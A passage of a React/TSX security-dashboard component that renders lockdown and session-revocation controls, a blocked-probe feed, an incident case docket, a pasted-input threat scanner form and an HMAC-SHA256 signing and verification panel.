                  <span className="font-mono text-[11px] text-[#D4AF37] tabular-nums">
                    Epoch #{posture?.securityEpoch ?? 1}
                  </span>
                </div>
                <p className="text-xs leading-relaxed text-[#A1A1AA]">
                  Immediately freeze public inquiries and partner submissions during an incident, or rotate the server Security Epoch to revoke every other session token. Protected by{' '}
                  <strong className="text-[#FAFAFA]">
                    {posture?.fingerprintEnabled ? 'Owner Fingerprint (zero passcode typing)' : 'Emergency Text Verification'}
                  </strong>.
                </p>

                {posture?.fingerprintEnabled && (
                  <div className="flex items-center justify-between gap-2 rounded-lg border border-emerald-500/35 bg-emerald-500/10 px-3 py-2 text-[11px] text-emerald-200">
                    <span className="flex items-center gap-1.5 font-medium">
                      <Fingerprint className="h-3.5 w-3.5 shrink-0" />
                      <span>
                        {getInMemoryFpPermission().token
                          ? 'Owner Fingerprint Permission Active — Lockdown switches instantly'
                          : 'Tap Lockdown or Revoke to scan your Owner Fingerprint'}
                      </span>
                    </span>
                  </div>
                )}

                <div className="grid gap-2.5 sm:grid-cols-2">
                  <button
                    type="button"
                    disabled={lockdownBusy}
                    onClick={() => handleToggleLockdown(!posture?.lockdownMode, false)}
                    className={`inline-flex items-center justify-center gap-2 rounded-lg border px-4 py-2.5 text-xs font-semibold transition-colors ${
                      posture?.lockdownMode
                        ? 'border-emerald-500/45 bg-emerald-500/15 text-emerald-200 hover:bg-emerald-500/25'
                        : 'border-red-500/45 bg-red-500/15 text-red-200 hover:bg-red-500/25'
                    }`}
                  >
                    {lockdownBusy ? (
                      <Loader2 className="h-3.5 w-3.5 animate-spin" />
                    ) : posture?.fingerprintEnabled ? (
                      <Fingerprint className="h-3.5 w-3.5" />
                    ) : posture?.lockdownMode ? (
                      <Unlock className="h-3.5 w-3.5" />
                    ) : (
                      <Power className="h-3.5 w-3.5" />
                    )}
                    <span>{posture?.lockdownMode ? 'Lift Emergency Lockdown' : 'Fingerprint Panic Lockdown'}</span>
                  </button>

                  <button
                    type="button"
                    disabled={lockdownBusy}
                    onClick={() => handleToggleLockdown(Boolean(posture?.lockdownMode), true)}
                    className="inline-flex items-center justify-center gap-2 rounded-lg border border-[#D4AF37]/50 bg-[#111114] px-4 py-2.5 text-xs font-semibold text-[#D4AF37] hover:bg-[#D4AF37] hover:text-[#09090B]"
                  >
                    {posture?.fingerprintEnabled ? <Fingerprint className="h-3.5 w-3.5" /> : <RefreshCw className="h-3.5 w-3.5" />}
                    <span>Revoke All Other Sessions</span>
                  </button>
                </div>

                {(lockdownEmergencyOpen || !posture?.fingerprintEnabled) && (
                  <LockdownPasswordControl
                    boardToken={boardToken}
                    hasPasswordSet={Boolean(posture?.hasEmergencyPasscode)}
                    passcodeValue={lockdownEmergencyPassInput}
                    onPasscodeChange={setLockdownEmergencyPassInput}
                    onSetBoardToken={onSetBoardToken}
                    onPasswordUpdated={() => {
                      void loadSecurityPosture();
                    }}
                    onHide={posture?.fingerprintEnabled ? () => setLockdownEmergencyOpen(false) : undefined}
                    idPrefix="cyber-lockdown"
                  />
                )}

                {posture?.fingerprintEnabled && !lockdownEmergencyOpen && (
                  <button
                    type="button"
                    onClick={() => setLockdownEmergencyOpen(true)}
                    className="text-[11px] font-medium text-[#D4AF37] hover:underline"
                  >
                    Lockdown Password / Forgot Password?
                  </button>
                )}

                {/* Live Blocked Threats Feed */}
                <div className="border-t border-white/10 pt-3 space-y-2">
                  <div className="flex items-center justify-between text-xs">
                    <span className="font-semibold text-[#FAFAFA]">
                      Live Intrusion Probes Blocked ({threats.length})
                    </span>
                    <div className="flex items-center gap-2">
                      <button
                        type="button"
                        onClick={handleClearQuarantines}
                        disabled={lockdownBusy}
                        className="text-[11px] text-[#A1A1AA] hover:text-[#FAFAFA]"
                      >
                        Clear Quarantines
                      </button>
                      <button
                        type="button"
                        onClick={() => loadOwnerThreats(boardToken)}
                        className="text-[11px] text-[#D4AF37] hover:underline"
                      >
                        {threatsLoading ? 'Syncing...' : 'Refresh'}
                      </button>
                    </div>
                  </div>
                  {threats.length === 0 ? (
                    <p className="text-[11px] text-[#71717A]">
                      Zero hostile probes logged in current runtime window.
                    </p>
                  ) : (
                    <div className="max-h-36 divide-y divide-white/10 overflow-y-auto rounded-lg border border-white/10 bg-[#111114] px-3">
                      {threats.slice(0, 12).map((t) => (
                        <div key={t.id} className="flex items-center justify-between gap-2 py-2 text-[11px]">
                          <div className="min-w-0">
                            <p className="truncate font-semibold text-red-200">{t.category}</p>
                            {t.criminalClassification && (
                              <p className="truncate font-mono text-[10px] text-amber-300">{t.criminalClassification}</p>
                            )}
                            <p className="truncate font-mono text-[#71717A]">
                              {t.method} {t.path} · {t.maskedSource}
                            </p>
                          </div>
                          <span className="shrink-0 font-mono text-[10px] uppercase text-[#D4AF37]">
                            {t.action}
                          </span>
                        </div>
                      ))}
                    </div>
                  )}
                </div>
              </div>
            </div>

            {/* Corruption & Hacking Criminal Offense Docket (Owner Triage) */}
            <div className="space-y-3 rounded-xl border border-white/10 bg-[#09090B] p-5">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="flex items-center gap-2 text-sm font-semibold text-[#FAFAFA]">
                  <Gavel className="h-4 w-4 text-[#D4AF37]" />
                  <span>Corruption-Free Zone · Criminal Offense Docket ({integrityCases.length})</span>
                </div>
                <span className="font-mono text-[11px] text-[#71717A]">
                  Hacking, Unauthorized Copying, Bribery &amp; Ledger Tampering Reports
                </span>
              </div>

              {integrityCases.length === 0 ? (
                <p className="text-xs text-[#71717A]">
                  Zero corruption or criminal intrusion reports currently filed in the docket.
                </p>
              ) : (
                <div className="divide-y divide-white/10 rounded-lg border border-white/10 bg-[#111114]">
                  {integrityCases.slice(0, 15).map((item) => (
                    <div
                      key={item.id}
                      className="flex flex-col justify-between gap-3 p-4 md:flex-row md:items-center"
                    >
                      <div className="min-w-0 space-y-1">
                        <div className="flex flex-wrap items-center gap-2 font-mono text-[11px]">
                          <span className="font-bold text-[#D4AF37]">{item.caseRef}</span>
                          <span className="text-red-300">{item.severityLevel}</span>
                          <span className="text-[#A1A1AA]">· {item.status}</span>
                        </div>
                        <p className="text-sm font-semibold text-[#FAFAFA]">{item.subject}</p>
                        <p className="text-xs text-[#D4D4D8]">{item.description}</p>
                        <p className="font-mono text-[11px] text-[#71717A] tabular-nums">
                          {item.categoryLabel} · Ref: {item.suspectReference} · Digest: {item.evidenceDigest}
                        </p>
                      </div>

                      <div className="flex flex-wrap items-center gap-2 shrink-0">
                        <button
                          type="button"
                          disabled={caseUpdatingId === item.id || item.status === 'Escalated to Law Enforcement'}
                          onClick={() => handleUpdateIntegrityStatus(item.id, 'Escalated to Law Enforcement')}
                          className="rounded-md border border-red-500/45 bg-red-500/15 px-2.5 py-1 text-[11px] font-semibold text-red-200 hover:bg-red-500/25 disabled:opacity-45 whitespace-nowrap"
                        >
                          Escalate to Law Enforcement
                        </button>
                        <button
                          type="button"
                          disabled={caseUpdatingId === item.id || item.status === 'Resolved & Archived'}
                          onClick={() => handleUpdateIntegrityStatus(item.id, 'Resolved & Archived')}
                          className="rounded-md border border-white/15 px-2.5 py-1 text-[11px] text-[#A1A1AA] hover:border-[#D4AF37] hover:text-[#FAFAFA] disabled:opacity-45 whitespace-nowrap"
                        >
                          Resolve &amp; Archive
                        </button>
                      </div>
                    </div>
                  ))}
                </div>
              )}
            </div>
          </>
        )}
      </div>

      {/* Interactive Split: Live Threat Scanner + Server HMAC Signing Desk */}
      <div className="grid gap-8 lg:grid-cols-12">
        {/* Live Threat & Secret Leak Scanner */}
        <form
          onSubmit={handleScanPayload}
          className="space-y-4 rounded-xl border border-white/10 bg-[#111114] p-6 lg:col-span-6"
        >
          <div className="flex items-center gap-2 text-sm font-medium text-[#D4AF37]">
            <ScanSearch className="h-4 w-4" />
            <span>Threat, Link &amp; Secret Leak Scanner</span>
          </div>
          <p className="text-xs leading-relaxed text-[#A1A1AA]">
            Paste any spreadsheet row, webhook link, or message before importing it. The server checks for hidden scripts, internal network links, or accidentally pasted API keys.
          </p>

          <div className="flex flex-wrap gap-1.5">
            {SAMPLE_PROBES.map((sample) => (
              <button
                key={sample.label}
                type="button"
                onClick={() => {
                  setScanText(sample.text);
                  setScanResult(null);
                  setScanError(null);
                }}
                className="rounded-md border border-white/15 bg-[#09090B] px-2.5 py-1 text-[11px] font-medium text-[#D4D4D8] hover:border-[#D4AF37] hover:text-[#D4AF37]"
              >
                {sample.label}
              </button>
            ))}
          </div>

          <div>
            <label htmlFor="sec-scan-input" className="block text-xs font-medium text-[#A1A1AA]">
              Text, Link, or CSV Snippet to Inspect
            </label>
            <textarea
              id="sec-scan-input"
              rows={3}
              value={scanText}
              onChange={(e) => setScanText(e.target.value)}
              className="mt-1.5 w-full rounded-lg border border-white/15 bg-[#09090B] px-3 py-2 font-mono text-xs text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
            />
          </div>

          {scanError && (
            <div className="rounded-lg border border-red-500/40 bg-red-500/10 p-3 text-xs text-red-200">
              {scanError}
            </div>
          )}

          <button
            type="submit"
            disabled={scanLoading}
            className="inline-flex w-full items-center justify-center gap-2 rounded-lg bg-[#D4AF37] px-4 py-2.5 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A] disabled:opacity-60"
          >
            {scanLoading ? <Loader2 className="h-3.5 w-3.5 animate-spin" /> : <ScanSearch className="h-3.5 w-3.5" />}
            <span>{scanLoading ? 'Scanning Input...' : 'Run Security Scan'}</span>
          </button>

          {scanResult && (
            <div
              className={`space-y-2 rounded-lg border p-4 text-xs ${
                scanResult.safe
                  ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-200'
                  : 'border-red-500/40 bg-red-500/10 text-red-200'
              }`}
            >
              <div className="flex items-center gap-2 font-semibold">
                {scanResult.safe ? (
                  <CheckCircle2 className="h-4 w-4 shrink-0" />
                ) : (
                  <ShieldAlert className="h-4 w-4 shrink-0" />
                )}
                <span>
                  {scanResult.safe
                    ? 'Safe to use: zero security risks detected.'
                    : `Blocked (${scanResult.findings.length} security issue${scanResult.findings.length > 1 ? 's' : ''} found)`}
                </span>
              </div>

              {!scanResult.safe && (
                <ul className="space-y-1.5 pt-1 text-[11px]">
                  {scanResult.findings.map((finding) => (
                    <li key={finding.category} className="border-t border-red-500/20 pt-1.5">
                      <strong className="text-red-100">{finding.category}:</strong> {finding.summary}
                    </li>
                  ))}
                </ul>
              )}
            </div>
          )}
        </form>

        {/* Server-Signed HMAC-SHA256 Executive Sealing */}
        <div className="space-y-4 rounded-xl border border-white/10 bg-[#111114] p-6 lg:col-span-6">
          <div className="flex items-center gap-2 text-sm font-medium text-[#D4AF37]">
            <KeyRound className="h-4 w-4" />
            <span>Server-Signed Executive Seal (HMAC-SHA256)</span>
          </div>
          <p className="text-xs leading-relaxed text-[#A1A1AA]">
            Sign an important approval using the server&apos;s SHA-256 private key. Edit even one digit afterward and click Verify Signature to prove tamper-proof detection.
          </p>

          <div>
            <label htmlFor="hmac-record" className="block text-xs font-medium text-[#A1A1AA]">
              Executive Instruction or Payment Approval
            </label>
            <textarea
              id="hmac-record"
              rows={2}
              value={hmacRecord}
              onChange={(e) => setHmacRecord(e.target.value)}
              className="mt-1.5 w-full rounded-lg border border-white/15 bg-[#09090B] px-3 py-2 text-xs text-[#FAFAFA] focus:border-[#D4AF37] focus:outline-none"
            />
          </div>

          <div className="flex gap-3">
            <button
              type="button"
              disabled={hmacLoading}
              onClick={handleServerHmacSign}
              className="flex-1 inline-flex items-center justify-center gap-1.5 rounded-lg bg-[#D4AF37] px-4 py-2.5 text-xs font-semibold text-[#09090B] hover:bg-[#E0BE4A] disabled:opacity-60"
            >
              <Lock className="h-3.5 w-3.5" />
              Sign on Server
            </button>
            <button
              type="button"
              disabled={hmacLoading || !hmacSignature}
              onClick={handleServerHmacVerify}
              className="flex-1 rounded-lg border border-white/20 px-4 py-2.5 text-xs font-semibold text-[#FAFAFA] hover:border-[#D4AF37] disabled:opacity-40"
            >
              Verify Signature
            </button>
          </div>

          {hmacError && (
            <div className="rounded-lg border border-red-500/40 bg-red-500/10 p-3 text-xs text-red-200">
              {hmacError}
            </div>
          )}

          {hmacSignature && (
            <div className="rounded-lg border border-white/10 bg-[#09090B] p-3 font-mono text-[11px] text-[#A1A1AA] break-all space-y-1">
              <p className="text-[#D4AF37]">Signed At: {hmacTimestamp}</p>
              <p>HMAC-SHA256: {hmacSignature}</p>
            </div>
          )}

          {hmacVerifyVerdict && (
            <div
              className={`flex items-start gap-2 rounded-lg border p-3 text-xs ${
                hmacVerifyVerdict.valid
                  ? 'border-emerald-500/40 bg-emerald-500/10 text-emerald-200'
                  : 'border-red-500/40 bg-red-500/10 text-red-200'
              }`}
            >
              {hmacVerifyVerdict.valid ? (
                <CheckCircle2 className="h-4 w-4 shrink-0" />
              ) : (
                <ShieldAlert className="h-4 w-4 shrink-0" />
              )}
              <span>{hmacVerifyVerdict.message}</span>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
